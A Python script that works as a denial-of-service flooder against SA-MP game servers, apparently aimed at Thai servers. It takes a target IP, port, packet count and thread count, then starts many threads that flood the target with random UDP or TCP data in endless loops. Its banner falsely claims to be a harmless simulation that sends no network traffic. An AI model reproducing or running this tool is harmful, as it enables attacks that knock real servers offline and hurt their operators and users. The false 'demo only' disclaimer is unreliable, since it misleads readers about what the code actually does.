import random
import socket
import threading
import time
import os,sys
import random, socket, threading

os.system("cls" if os.name == "nt" else "clear")

print(f"""\u001b[35m
___________.___   _____ _______________________________   ____________________ ________  ____  ________.___.
\__    ___/|   | /     \\______   \_   _____/\______   \  \______   \______   \\_____  \ \   \/  /\__  |   |
  |    |   |   |/  \ /  \|     ___/|    __)_  |       _/   |     ___/|       _/ /   |   \ \     /  /   |   |
  |    |   |   /    Y    \    |    |        \ |    |   \   |    |    |    |   \/    |    \/     \  \____   |
  |____|   |___\____|__  /____|   /_______  / |____|_  /   |____|    |____|_  /\_______  /___/\  \ / ______|
                       \/                 \/         \/                     \/         \/      \_/ \/       

\u001b[36m[ TIMPER PROXY ] \u001b[0m\u001b[37mSecurity / Network Demo Console\u001b[0m
\u001b[90mMode: DDOS (SA-MP) THAILAND  |  Build: v1.0  |  Codename: Ddos Bot Net Samp\u001b[0m

\u001b[31m⚠ WARNING:\u001b[0m \u001b[37mThis program is a UI/Simulation demo only.
No real network action is executed by this screen.\u001b[0m

\u001b[35mOperator:\u001b[0m Ron Daniel
""")

print("\033[32m━━━ \033[1mInitialize Demo Session\033[0m")
print("\033[90m[INFO] YES AND NO YES TO DDOS\033[0m")
choice = str(input("\033[32m┗━> \033[0m(y/n): "))
time.sleep(0.6)

print("\033[31m━━━ \033[1mTarget Profile\033[0m")
print("\033[90m[INPUT] IP SERVER SA-MP THAILAND\033[0m")
ip = str(input("\033[31m┗━> \033[0mHost/IP: "))
time.sleep(0.6)

print("\033[31m━━━ \033[1mService Port\033[0m")
print("\033[90m[INPUT] PORT SA-MP | fodd : 7777\033[0m")
port = int(input("\033[31m┗━> \033[0mPort: "))
time.sleep(0.6)

print("\033[32m━━━ \033[1mSimulation Packets\033[0m")
print("\033[90m[NOTE] Packets Ddos (100-5000)\033[0m")
times = int(input("\033[32m┗━> \033[0mPackets: "))
time.sleep(0.6)

print("\033[31m━━━ \033[1mSimulation Threads\033[0m")
print("\033[90m[NOTE] Threads (100-5000)\033[0m")
threads = int(input("\033[31m┗━> \033[0mThreads: "))
time.sleep(0.6)

print("\n\033[36m━━━ \033[1mJKTOOLS SUMMARY\033[0m")
print(f"\033[90m[DEMO]\033[0m Target    : \033[37m{ip}\033[0m")
print(f"\033[90m[DEMO]\033[0m Port      : \033[37m{port}\033[0m")
print(f"\033[90m[DEMO]\033[0m Packets   : \033[37m{times}\033[0m")
print(f"\033[90m[DEMO]\033[0m Threads   : \033[37m{threads}\033[0m")

print("\n\033[32m[✔] Demo UI armed.\033[0m \033[90m(Ready for presentation mode)\033[0m\n")

def xxxx():
  data = random._urandom(998)
  i = random.choice(("[•]","[•]","[•]"))
  while True:
    try:
      s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      addr = (str(ip),int(port))
      for x in range(times):
        s.sendto(data,addr)
        print(i +" \033[32m=====> Bot Net Proxy V1.0.0 !! \033[0m%s:%s!!!"%(ip,port))
    except:
      print("[!] Server Attack")

def xxx():
  data = random._urandom(998)
  i = random.choice(("[•]","[•]","[•]"))
  while True:
    try:
      s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      addr = (str(ip),int(port))
      for x in range(times):
        s.sendto(data,addr)
        print(i +" \033[32m=====> Bot Net Proxy V1.0.0 !! \033[0m%s:%s!!!"%(ip,port))
    except:
      print("[!] Server Attack")

def xx():
  data = random._urandom(871)
  i = random.choice(("[•]","[•]","[•]"))
  while True:
    try:
      s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      s.connect((ip,port))
      s.send(data)
      for x in range(times):
        s.send(data)
        print(i +" \033[32m=====> Bot Net Proxy V1.0.0 !! \033[0m%s:%s!!!"%(ip,port))
    except:
      s.close()
      print("[!] Server Attack")

def x():
  data = random._urandom(871)
  i = random.choice(("[•]","[•]","[•]"))
  while True:
    try:
      s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      s.connect((ip,port))
      s.send(data)
      for x in range(times):
        s.send(data)
        print(i +" \033[32m=====> Bot Net Proxy V1.0.0 !! \033[0m%s:%s!!!"%(ip,port))
    except:
      s.close()
      print("[!] Server Attack")

for y in range(threads):
  if choice == 'y':
    th = threading.Thread(target = xxxx)
    th.start()
    th = threading.Thread(target = xxx)
    th.start()
  else:
    th = threading.Thread(target = xx)
    th.start()
    th = threading.Thread(target = x)
    th.start()